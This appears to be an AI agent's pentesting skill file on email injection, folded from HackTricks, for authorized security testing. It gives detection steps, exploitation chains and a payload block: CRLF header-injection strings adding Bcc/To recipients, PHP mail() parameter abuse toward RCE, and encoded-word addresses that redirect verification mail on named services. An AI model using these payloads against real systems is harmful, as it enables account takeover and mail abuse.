---
name: email-injection
description: Email header and recipient injection in application-sent mail. Covers CRLF injection into To/Cc/Bcc/Subject/headers, extra-recipient injection, verification/reset-link redirection, and mail() fifth-parameter argument injection to the MTA. Triggers: user input placed into outbound email headers or sendmail arguments; signup, contact, and reset flows. Use when the app composes email from user-controlled fields — chains to account takeover via redirected verification.
---

# email-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `email-injections.md`

## Cards

<!-- card:email-injections.md -->
### ▸ Email Injections
*source: `methodology/cards/vuln/email-injections.md`*

# Email Injections

`pentesting-web/email-injections.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/email-injections.md)

> Injecting headers/recipients into application-sent mail and abusing email-name parsing — adds Cc/Bcc/To/Subject, exploits PHP mail() 5th param for RCE, and splits the email atom to redirect verification mail for account takeover.

## Fire when you see (fingerprints)
- Forms whose input lands in a sent email: contact, feedback, password reset, verification, invite, name fields
- Inputs reflected into email headers (From/To/Subject/Cc/Bcc)
- PHP backend using mail() with an attacker-influenced 5th parameter ($additional_parameters)
- Signup/verification flows that let you register arbitrary-domain emails (GitHub, GitLab, Cloudflare Zero Trust, Salesforce)
- SSO providers that allow XSS payloads or unverified emails in the email address
- Joomla (Punycode <style tag injection -> CSS CSRF-token exfiltration)
- AWS SES sending (Hard Bounce Rate ~10% threshold)


## Detection
- Inject CRLF (%0A / %0D%0A) after the sender argument and observe extra recipients/headers landing
- Inject double line feed (%0A%0A) to overwrite the email body
- Test email-name normalization: john.doe+tag@ , john.doe(comment)@ , john.doe@[127.0.0.1] forms
- Fuzz encoded-word email splitting (=?utf-8?q?...?=) to see which address the verification mail actually reaches
- For PHP mail(): check if you control $additional_parameters (passed to sendmail cmdline, sanitized only by escapeshellcmd)


## Exploitation
- Header injection via CRLF after sender: add Cc/Bcc (mass-send), add To (copy attacker), add/replace Subject, rewrite body
- PHP mail() 5th-parameter abuse: inject extra sendmail parameters; depending on MTA (Sendmail/Postfix/Exim) leak files or achieve RCE (exploitbox Pwning PHP Mail paper)
- Email-atom splitting via encoded words to make verification mail go to attacker-chosen address while registering victim-domain address -> access victim company resources
- PHP 256 overflow in chr() to smuggle @ etc. into email names
- SSO XSS: register provider email containing XSS payload, login to a service that doesn't sanitize the email -> XSS
- SSO ATO: create unverified-email account at a provider (Salesforce) then login to a service that trusts the provider -> access any account
- Reply-To abuse: From: company.com + Reply-To: attacker.com to capture automatic replies
- Punycode -> inject <style into Joomla -> CSS-based CSRF token exfiltration


## Escalation
- Verification-mail redirect -> account takeover / access to sensitive victim-company locations
- mail() parameter injection -> local file read -> RCE
- SSO unverified-email trust -> takeover of any account on the relying service
- Reply-To capture -> interception of internal auto-reply content


## Bypasses
- Email whitelist/allowlist bypass via encoded-word and quoted forms (see video-referenced figures)
- Plus-tag, parenthesized-comment, and bracketed-IP forms that normalize to a trusted base address
- PHP 256 chr() overflow and Punycode to smuggle metacharacters past name validation


## Payloads
```
From:sender@domain.com%0ACc:recipient@domain.co,%0ABcc:recipient1@domain.com
From:sender@domain.com%0ATo:attacker@domain.com
From:sender@domain.com%0ASubject:This is%20Fake%20Subject
From:sender@domain.com%0A%0AMy%20New%20Fake%20Message. (body overwrite)
Ignored-parts: john.doe+intigriti@example.com , john.doe(intigriti)@example.com -> john.doe@example.com
IP domains: john.doe@[127.0.0.1] , john.doe@[IPv6:2001:db8::1]
Encoded-word: =?utf-8?q?=41=42=43?=hi@example.com -> ABChi@example.com (also iso-8859-1, utf-7, base64 =?utf-8?b?QUJD?=)
GitHub: =?x?q?collab=40psres.net=3e=00?=foo@example.com (=40 @, =3e >, =00 null -> mails collab@psres.net)
Zendesk: "=?x?q?collab=22=40psres.net=3e=00==3c22x?="@example.com
GitLab: =?x?q?collab=40psres.net_?=foo@example.com (underscore as space)
Punycode: x@xn--svg/-9x6 -> x@<svg/
Target injection shape: RCPT TO:<"collab@psres.net>collab"@example.com>
```


## Tools
- Burp Suite Turbo Intruder script to fuzz email-format splitting combinations (ships with likely-working combos)
- Hackvertor Burp extension to craft email-splitting attacks


## Notes
- sendmail interface varies by MTA (Sendmail/Postfix/Exim) — available abuse options differ by installed binary
- AWS SES Hard Bounce Rate ~10% can suspend sending — relevant to bounce-based abuse but also an availability/reputation concern
- Account-takeover note: a provider may flag whether an email was verified (Salesforce) — the relying app should honor that flag


## Diagrams to review (not in text)
- `../images/image (812).png` — Whitelist-bypass technique screenshot (from YouTube talk v=4ZsTKvfP1g0) — look for the specific allowlist-bypass email string/format shown; text does not restate it
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (812).png
- `../images/image (626).png` — Quotes-based email-injection technique screenshot (same talk) — look for the quoted local-part email format demonstrated; not restated in prose
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (626).png
- `../images/image (1131).png` — 'Other vulns' screenshot (same talk) — look for the additional email-related vuln/technique depicted; not described in text
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1131).png


## Related
- content-spoofing-text-injection.md (text/HTML injection into sent mail)
- PortSwigger research: Splitting the email atom

---

